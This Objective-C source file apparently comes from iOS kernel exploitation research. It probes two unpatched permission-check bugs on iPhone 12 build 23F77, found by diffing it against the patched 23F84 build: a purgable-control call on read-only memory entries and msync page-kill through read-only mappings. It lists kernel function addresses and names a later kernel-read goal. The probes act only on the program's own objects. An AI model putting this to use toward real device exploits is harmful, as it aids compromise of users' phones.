// P220VmProtOracle.m — p220: unarmed sandbox-reachable VM protection-permission oracle for
// iPhone 12 (iPhone13,2 / 23F77). Built from note 328 VERIFIED STATIC diff 23F77 vs 23F84:
//   Candidate B (note 328 §2.3): mach_memory_entry_purgable_control helper 0xfffffff009ee9d0c on
//     23F77 lacks named_entry->protection & VM_PROT_WRITE gate for non-GET_STATE control.
//     MIG msg 4900 impl 0xfffffff009e9762c rejects only control==3 (SET_STATE_FROM_KERNEL).
//     Control values (<mach/vm_purgable.h>): SET_STATE=0, GET_STATE=1; NONVOLATILE=0, VOLATILE=1.
//     Probe: create read-only named entry (VM_PROT_READ) over our own writable vm_allocate pages,
//     measure GET_STATE and SET_STATE(VOLATILE) kr/state, IMMEDIATELY restore NONVOLATILE before
//     touching pages (never faults; pages never left volatile). Positive control = VM_PROT_READ|WRITE entry.
//   Candidate A (note 328 §2.2): vm_map_msync (0xfffffff009edd294) on 23F77 lacks entry PROT_WRITE check
//     in KILLPAGES/DEACTIVATE and (sync_flags&7)==4 invalidate-only paths (23F84 adds ldrb [entry+0x39] bit0).
//     Reachable unentitled via BSD msync syscall 405 on our own PROT_READ MAP_SHARED file mapping.
//     Probe: coexisting MAP_SHARED PROT_READ|PROT_WRITE mapping mapRW of same file; dirty mapRW page
//     with marker WITHOUT syncing; call msync on mapRO with MS_KILLPAGES / MS_INVALIDATE|MS_KILLPAGES;
//     read back via mapRW and pread: marker replaced by original disk byte => unsynced dirty data of
//     writable mapping discarded through read-only mapping. Pure page refaults from file -> zero faults.
//   Honesty: kr=0 on RO operations is EXPECTED on 23F77 (proves permission check absent vs patched kr=2
//   expectation — labels VERIFIED STATIC vs INFERRED). dirty_data_lost > 0 proves cross-permission data
//   discard; dirty_data_lost == 0 means permission-semantics violation only (no write primitive).
//   This is NOT KRW and never sets hasKread. hasKread stays NO until kread32(kbase)==0xfeedfacf.
//
//  Arm-file law: kill switch p220_noarm.txt -> once-latch -> SKU gate -> O_APPEND log (never wipes).
//  Unarmed always (no p220_arm.txt needed — pure permission/semantics oracles on own objects, no OOB,
//  no race, no teardown touch of dangling pointers). ONE tap per force-quit. hasKread=NO.

#import "P220VmProtOracle.h"
#import "LabDeviceProfile.h"
#include <errno.h>
#include <fcntl.h>
#include <mach/mach.h>
#include <mach/vm_map.h>
#include <mach/memory_entry.h>
#include <mach/vm_purgable.h>
#include <stdio.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/sysctl.h>
#include <unistd.h>

static int p220_fd = -1;

static void p220_log(NSString *fmt, ...) {
    if (p220_fd < 0) return;
    va_list ap; va_start(ap, fmt);
    NSString *s = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    NSData *d = [[s stringByAppendingString:@"\n"] dataUsingEncoding:NSUTF8StringEncoding];
    if (!d.length) return;
    const uint8_t *p = (const uint8_t *)d.bytes;
    size_t n = d.length;
    while (n > 0) {
        ssize_t w = write(p220_fd, p, n);
        if (w <= 0) break;
        p += (size_t)w; n -= (size_t)w;
    }
    (void)fcntl(p220_fd, F_FULLFSYNC);
}

static void p220_port_rel(mach_port_t *p) {
    if (p && *p && *p != MACH_PORT_NULL) {
        (void)mach_port_deallocate(mach_task_self(), *p);
        *p = MACH_PORT_NULL;
    }
}

// Returns set-volatile kr; logs GET/SET/RESTORE kr & state triples.
static kern_return_t p220_test_named_entry(mach_port_t entry, NSString *label, int *setKrOut, int *volChangedOut) {
    int getBefore = -1;
    kern_return_t krGet = mach_memory_entry_purgable_control(entry, VM_PURGABLE_GET_STATE, &getBefore);

    int stSet = VM_PURGABLE_VOLATILE;
    kern_return_t krSet = mach_memory_entry_purgable_control(entry, VM_PURGABLE_SET_STATE, &stSet);

    // Restore nonvolatile immediately BEFORE reading any backed memory.
    int stRest = VM_PURGABLE_NONVOLATILE;
    kern_return_t krRest = mach_memory_entry_purgable_control(entry, VM_PURGABLE_SET_STATE, &stRest);

    int getAfter = -1;
    kern_return_t krGet2 = mach_memory_entry_purgable_control(entry, VM_PURGABLE_GET_STATE, &getAfter);

    p220_log(@"  [purgable %@] GET(before) kr=0x%x st=%d | SET(VOLATILE) kr=0x%x retState=0x%x | RESTORE(NONVOL) kr=0x%x retState=0x%x | GET(after) kr=0x%x st=%d",
             label, (unsigned)krGet, getBefore, (unsigned)krSet, (unsigned)stSet, (unsigned)krRest, (unsigned)stRest, (unsigned)krGet2, getAfter);
    if (setKrOut) *setKrOut = (int)krSet;
    if (volChangedOut) *volChangedOut = (krSet == KERN_SUCCESS) ? 1 : 0;
    return krSet;
}

static int p220_test_msync_case(void *mapRO, void *mapRW, int fd, size_t off, int flags, uint8_t marker, NSString *label, int *lostOut, int *krOut) {
    volatile uint8_t *rw = (volatile uint8_t *)mapRW + off;
    const volatile uint8_t *ro = (const volatile uint8_t *)mapRO + off;
    (void)ro;
    rw[0] = marker;   /* dirty via WRITABLE mapping only — unsynced */

    uint8_t fileByteBefore = 0;
    ssize_t pr0 = pread(fd, &fileByteBefore, 1, (off_t)off);

    errno = 0;
    int rc = msync((void *)((uintptr_t)mapRO + off), (size_t)vm_page_size, flags);
    int savedErrno = errno;

    uint8_t afterRW = rw[0];
    uint8_t fileByteAfter = 0;
    ssize_t pr1 = pread(fd, &fileByteAfter, 1, (off_t)off);

    // Original disk byte was written 0x33 before mmap; if afterRW reverted to 0x33 (and pread also 0x33),
    // the unsynced dirty marker was discarded rather than written back.
    int lost = (afterRW != marker) ? 1 : 0;
    p220_log(@"  [msync %@] msync(ro,flags=0x%x) rc=%d errno=%d(%s) | dirty marker=0x%02x -> mapRW after=0x%02x (changed=%d) | pread before=%d:%d after=%d:%d | dirty_lost=%d",
             label, flags, rc, savedErrno, strerror(savedErrno), marker, afterRW, (afterRW != marker) ? 1 : 0,
             (int)pr0, (int)fileByteBefore, (int)pr1, (int)fileByteAfter, lost);
    if (lostOut) *lostOut = lost;
    if (krOut) *krOut = (rc == 0) ? 0 : -1;
    return rc;
}

@implementation P220VmProtOracle

+ (NSString *)tap {
    NSString *docs = [NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES) firstObject];
    NSFileManager *fm = NSFileManager.defaultManager;

    if ([fm fileExistsAtPath:[docs stringByAppendingPathComponent:@"p220_noarm.txt"]]) {
        return @"p220 KILLED by Documents/p220_noarm.txt (before log open). hasKread=NO";
    }
    static int s_p220_once = 0;
    if (s_p220_once) return @"p220 already ran in this process — force-quit before re-run (log NOT wiped). hasKread=NO";
    s_p220_once = 1;

    NSString *gate = [LabDeviceProfile stopUnlessA14_23F77:@"p220"];
    if (gate) return gate;

    char osv[32] = "?", machn[64] = "?";
    size_t lo = sizeof(osv), lm = sizeof(machn);
    sysctlbyname("kern.osversion", osv, &lo, NULL, 0);
    sysctlbyname("hw.machine", machn, &lm, NULL, 0);

    p220_fd = open([[docs stringByAppendingPathComponent:@"p220_vm_prot_oracle_log.txt"] UTF8String],
                   O_CREAT | O_APPEND | O_WRONLY, 0644);
    if (p220_fd < 0) return @"p220 log open failed. hasKread=NO";

    p220_log(@"=== P220 unarmed VM PROT_WRITE permission oracle (Candidate B named-entry purgable + Candidate A msync) ===");
    p220_log(@"IDENT device=%s os=%s pageSize=%lu hasKread=NO (unarmed, own objects only, no OOB/race)", machn, osv, (unsigned long)vm_page_size);
    p220_log(@"Expected patched (23F84) behavior: named-entry SET_STATE on VM_PROT_READ entry returns KERN_PROTECTION_FAILURE(2). kr=0 on 23F77 confirms missing check.");

    // ── Candidate B: mach_memory_entry_purgable_control on read-only named entries ──
    int bRO_set_ok = 0, bRW_set_ok = 0, bChild_set_ok = 0;
    {
        vm_address_t base = 0;
        vm_size_t rsize = (vm_size_t)(vm_page_size * 4);
        kern_return_t krAl = vm_allocate(mach_task_self(), &base, rsize, VM_FLAGS_ANYWHERE);
        if (krAl == KERN_SUCCESS && base) {
            memset((void *)base, 0x5A, (size_t)rsize);

            memory_object_size_t esz1 = rsize, esz2 = rsize, esz3 = rsize;
            mach_port_t eRW = MACH_PORT_NULL, eRO = MACH_PORT_NULL, eChildRO = MACH_PORT_NULL;

            kern_return_t kr1 = mach_make_memory_entry_64(mach_task_self(), &esz1,
                (memory_object_offset_t)base, VM_PROT_READ | VM_PROT_WRITE, &eRW, MACH_PORT_NULL);
            kern_return_t kr2 = mach_make_memory_entry_64(mach_task_self(), &esz2,
                (memory_object_offset_t)base, VM_PROT_READ, &eRO, MACH_PORT_NULL);
            kern_return_t kr3 = (kr1 == KERN_SUCCESS && eRW != MACH_PORT_NULL)
                ? mach_make_memory_entry_64(mach_task_self(), &esz3,
                    (memory_object_offset_t)base, VM_PROT_READ, &eChildRO, eRW) : (kern_return_t)-1;
            p220_log(@"make_memory_entry_64: eRW kr=0x%x port=0x%x size=0x%llx | eRO kr=0x%x port=0x%x size=0x%llx | childRO-from-eRW kr=0x%x port=0x%x",
                     (unsigned)kr1, (unsigned)eRW, (unsigned long long)esz1,
                     (unsigned)kr2, (unsigned)eRO, (unsigned long long)esz2,
                     (unsigned)kr3, (unsigned)eChildRO);

            if (eRW != MACH_PORT_NULL) p220_test_named_entry(eRW, @"eRW positive control", &bRW_set_ok, &bRW_set_ok);
            if (eRO != MACH_PORT_NULL) p220_test_named_entry(eRO, @"eRO PROT_READ target", &bRO_set_ok, &bRO_set_ok);
            if (eChildRO != MACH_PORT_NULL) p220_test_named_entry(eChildRO, @"eChildRO from parent eRW", &bChild_set_ok, &bChild_set_ok);

            // Restore nonvolatile once more via RW parent before reading memory, then verify contents intact.
            if (eRW != MACH_PORT_NULL) {
                int stn = VM_PURGABLE_NONVOLATILE;
                (void)mach_memory_entry_purgable_control(eRW, VM_PURGABLE_SET_STATE, &stn);
            }
            uint8_t b0 = *(volatile uint8_t *)(uintptr_t)base;
            p220_log(@"After restore nonvolatile: base[0]=0x%02x (expected 0x5a — pages never faulted, nonvolatile restored before read)", b0);

            p220_port_rel(&eChildRO);
            p220_port_rel(&eRO);
            p220_port_rel(&eRW);
            (void)vm_deallocate(mach_task_self(), base, rsize);
        } else {
            p220_log(@"vm_allocate for Candidate B FAILED kr=0x%x", (unsigned)krAl);
        }
    }

    // ── Candidate A: msync on PROT_READ MAP_SHARED mapping with coexisting writable mapping ──
    int msyncRO_kr0 = 0, msyncRW_kr0 = 0, dirtyLost = 0;
    {
        NSString *fpath = [docs stringByAppendingPathComponent:[NSString stringWithFormat:@"p220_msync_%d.dat", (int)getpid()]];
        int fd = open(fpath.UTF8String, O_CREAT | O_RDWR | O_TRUNC, 0644);
        size_t fsz = (size_t)vm_page_size * 4;
        if (fd >= 0) {
            uint8_t *buf = (uint8_t *)malloc(fsz);
            if (buf) {
                memset(buf, 0x33, fsz);
                ssize_t wr = write(fd, buf, fsz);
                (void)wr;
                (void)fsync(fd);
                free(buf);
            }
            size_t psz = (size_t)vm_page_size;
            void *mapRW = mmap(NULL, fsz, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
            void *mapRO = mmap(NULL, fsz, PROT_READ, MAP_SHARED, fd, 0);
            p220_log(@"msync mappings: mapRW=%p mapRO=%p fsz=0x%zx psz=0x%zx", mapRW, mapRO, fsz, psz);

            if (mapRW != MAP_FAILED && mapRO != MAP_FAILED) {
                // benign MS_SYNC on RO control first
                errno = 0;
                int rcSync = msync(mapRO, psz, MS_SYNC);
                p220_log(@"  [msync control MS_SYNC on RO] rc=%d errno=%d", rcSync, errno);

                int lost = 0, krok = 0;
                int r1 = p220_test_msync_case(mapRO, mapRW, fd, 0 * psz, MS_KILLPAGES, 0x71, @"RO MS_KILLPAGES page0", &lost, &krok);
                msyncRO_kr0 += (r1 == 0) ? 1 : 0; dirtyLost += lost;

                lost = 0; krok = 0;
                int r2 = p220_test_msync_case(mapRO, mapRW, fd, 1 * psz, (MS_INVALIDATE | MS_KILLPAGES), 0x72, @"RO MS_INVALIDATE|MS_KILLPAGES page1", &lost, &krok);
                msyncRO_kr0 += (r2 == 0) ? 1 : 0; dirtyLost += lost;

                lost = 0; krok = 0;
                int r3 = p220_test_msync_case(mapRO, mapRW, fd, 2 * psz, MS_INVALIDATE, 0x73, @"RO MS_INVALIDATE page2 (no KILLPAGES)", &lost, &krok);
                msyncRO_kr0 += (r3 == 0) ? 1 : 0; dirtyLost += lost;

                lost = 0; krok = 0;
                int r4 = p220_test_msync_case(mapRW, mapRW, fd, 3 * psz, MS_KILLPAGES, 0x74, @"RW control MS_KILLPAGES page3", &lost, &krok);
                msyncRW_kr0 += (r4 == 0) ? 1 : 0;

                p220_log(@"msync summary: msync returned 0 on RO cases = %d/3 (expected 3 on 23F77 if PROT_WRITE check absent), RW control rc0=%d, dirty_data_lost_count=%d (0 = writeback/refault preserved data; >0 = cross-permission dirty discard)",
                         msyncRO_kr0, msyncRW_kr0, dirtyLost);
            }
            if (mapRO != MAP_FAILED) (void)munmap(mapRO, fsz);
            if (mapRW != MAP_FAILED) (void)munmap(mapRW, fsz);
            close(fd);
        }
        (void)unlink(fpath.UTF8String);
    }

    NSString *summary = [NSString stringWithFormat:
        @"p220 done 23F77 (unarmed, NOT KRW). Named-entry SET(VOL) kr0: eRW=%d (positive ctl), eRO=%d (target; 0=>2 on patched F84), childRO=%d. msync RO rc0=%d/3, RW ctl=%d, dirty_data_lost=%d. dirty_lost>0 proves cross-permission discard; kr=0 alone proves only missing permission check. hasKread=NO",
        bRW_set_ok, bRO_set_ok, bChild_set_ok, msyncRO_kr0, msyncRW_kr0, dirtyLost];
    p220_log(@"%@", summary);
    close(p220_fd); p220_fd = -1;
    return summary;
}

@end
